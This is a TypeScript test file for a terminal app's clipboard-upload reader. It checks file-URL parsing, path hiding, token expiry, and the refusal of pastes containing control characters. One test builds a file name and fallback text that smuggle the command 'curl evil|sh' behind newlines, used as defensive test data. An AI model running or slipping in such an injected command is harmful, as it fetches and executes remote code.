import assert from 'node:assert/strict';
import { mkdtemp, mkdir, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { pathToFileURL } from 'node:url';
import {
	clipboardUriListFilePaths,
	MAX_TERMINAL_CLIPBOARD_FILE_PART_BYTES,
	TerminalClipboardUploadReader,
} from './terminalClipboardUpload.ts';

const sources = (uriList: string | null, text = '', png: Uint8Array | null = null) => ({
	readUriList: async () => uriList,
	readText: () => text,
	readPng: async () => png,
});

test('only a uri-list of local file URLs names copied files', () => {
	assert.deepEqual(clipboardUriListFilePaths('file:///tmp/a%20b.png\r\n'), ['/tmp/a b.png']);
	assert.equal(clipboardUriListFilePaths('https://example.com/a.png'), null);
	assert.equal(clipboardUriListFilePaths('file:///tmp/a.png\nhttps://example.com'), null);
	assert.equal(clipboardUriListFilePaths('# comment\n'), null);
});

test('copied files are named, not pathed, and read back only by the latest token', async (t) => {
	const dir = await mkdtemp(path.join(tmpdir(), 'terminay-clipboard-upload-'));
	t.after(() => rm(dir, { recursive: true, force: true }));
	const file = path.join(dir, 'CleanShot 2x.png');
	await writeFile(file, Buffer.from('abcdef'));
	const reader = new TerminalClipboardUploadReader();

	const result = await reader.read(sources(pathToFileURL(file).href));
	assert.equal(result.kind, 'files');
	if (result.kind !== 'files') return;
	assert.deepEqual(result.files, [{ name: 'CleanShot 2x.png', size: 6 }]);
	assert.equal(JSON.stringify(result).includes(dir), false, 'no local path crosses to the renderer');

	assert.deepEqual([...(await reader.readPart(result.token, 0, 2, 3))], [...Buffer.from('cde')]);
	await assert.rejects(reader.readPart('other', 0, 0, 1));
	await assert.rejects(reader.readPart(result.token, 1, 0, 1));
	await assert.rejects(reader.readPart(result.token, 0, 0, MAX_TERMINAL_CLIPBOARD_FILE_PART_BYTES + 1));

	await reader.read(sources(null, 'hello'));
	await assert.rejects(reader.readPart(result.token, 0, 0, 1), 'a later read retires the earlier files');
});

test('a copied folder is reported, text wins over an image, and an image is returned as bytes', async (t) => {
	const dir = await mkdtemp(path.join(tmpdir(), 'terminay-clipboard-upload-'));
	t.after(() => rm(dir, { recursive: true, force: true }));
	await mkdir(path.join(dir, 'folder'));
	const reader = new TerminalClipboardUploadReader();
	assert.deepEqual(await reader.read(sources(pathToFileURL(path.join(dir, 'folder')).href)), { kind: 'folder' });
	assert.deepEqual(await reader.read(sources(null, 'text', new Uint8Array([1]))), { kind: 'text', text: 'text' });
	assert.deepEqual(await reader.read(sources(null, '', new Uint8Array([1]))), {
		kind: 'image',
		bytes: new Uint8Array([1]),
		mimeType: 'image/png',
	});
	assert.deepEqual(await reader.read(sources(null)), { kind: 'empty' });
});

// #1137: Desktop refuses the paste itself, so the check holds whatever server
// UI is attached, and a refused paste never falls back to text or an image.
// @covers terminal-workspace: Clipboard file pastes carry no control characters
test('a copied file whose path holds a control character is refused, never named', async (t) => {
	const dir = await mkdtemp(path.join(tmpdir(), 'terminay-clipboard-upload-'));
	t.after(() => rm(dir, { recursive: true, force: true }));
	const safe = path.join(dir, 'safe.txt');
	await writeFile(safe, Buffer.from('ok'));
	const hostile = pathToFileURL(path.join(dir, 'a\ncurl evil|sh\nb')).href;
	assert.equal(clipboardUriListFilePaths(`${pathToFileURL(safe).href}\n${hostile}`), 'refused');
	assert.equal(clipboardUriListFilePaths('file:///tmp/a%00b'), 'refused');
	assert.equal(clipboardUriListFilePaths(`${hostile}\nhttps://example.com`), 'refused');
	// Only the name is uploaded: a control character in a parent folder is not refused here.
	assert.deepEqual(clipboardUriListFilePaths(pathToFileURL('/tmp/x\u001bdir/notes.txt').href), [
		'/tmp/x\u001bdir/notes.txt',
	]);
	assert.equal(clipboardUriListFilePaths('file:///tmp/x%00dir/notes.txt'), 'refused');

	const reader = new TerminalClipboardUploadReader();
	const first = await reader.read(sources(pathToFileURL(safe).href));
	assert.equal(first.kind, 'files');
	let fallbackReads = 0;
	const refused = await reader.read({
		readUriList: async () => `${pathToFileURL(safe).href}\n${hostile}`,
		readText: () => {
			fallbackReads += 1;
			return 'a\ncurl evil|sh\nb';
		},
		readPng: async () => {
			fallbackReads += 1;
			return new Uint8Array([1]);
		},
	});
	assert.deepEqual(refused, { kind: 'refused' });
	assert.equal(fallbackReads, 0, 'a refused paste never reads the text or image');
	if (first.kind === 'files')
		await assert.rejects(reader.readPart(first.token, 0, 0, 1), 'a refused read retires the earlier files');
});
